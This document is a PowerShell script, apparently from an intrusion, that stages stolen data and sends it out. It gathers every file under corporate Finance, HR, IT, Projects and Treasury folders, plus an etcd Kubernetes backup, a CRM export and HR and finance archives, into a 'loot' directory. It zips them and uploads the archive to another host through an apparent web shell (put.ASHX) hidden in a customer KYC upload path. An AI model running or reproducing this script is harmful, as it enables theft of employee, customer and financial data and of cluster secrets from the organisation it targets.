$ErrorActionPreference='Continue'
$L='C:\Temp\i267\loot'; New-Item -ItemType Directory -Force $L | Out-Null
$i=0
foreach($n in 'Finance','HR','IT','Projects','Treasury'){
 Get-ChildItem "C:\CorpData\$n" -Recurse -File -EA 0 | ForEach-Object {
   $i++; $rel=$_.FullName.Replace('C:\CorpData\','').Replace('\','__')
   Copy-Item $_.FullName ("$L\$i" + '__' + $rel) -Force -EA 0
 }
}
Copy-Item 'C:\CorpData\Backups\k8s\mizan-core-etcd-2026-12-04.db' "$L\etcd.db" -Force -EA 0
Copy-Item 'C:\CorpData\Backups\Archive\Finance_YearEnd_FY2025.zip' "$L\fy2025.zip" -Force -EA 0
Copy-Item 'C:\CorpData\Backups\Exports\crm_full_export_2026-10-31.csv' "$L\crm_oct.csv" -Force -EA 0
Copy-Item 'C:\CorpData\Backups\Exports\hr_snapshot_2026-10-31.zip' "$L\hr_oct.zip" -Force -EA 0
"copied $i"
$z='C:\Temp\i267\loot.zip'
if(Test-Path $z){ Remove-Item $z -Force }
Compress-Archive -Path "$L\*" -DestinationPath $z -CompressionLevel Optimal -Force -EA 0
"zip: " + (Get-Item $z -EA 0).Length
try { (New-Object Net.WebClient).UploadFile('http://10.10.1.20/uploads/kyc/CUS-777777/put.ASHX?p=C:\inetpub\mizanpay\uploads\kyc\CUS-777777\i267_loot.zip', $z) | Out-Null; "UPLOADED" } catch { "UPERR "+$_.Exception.Message }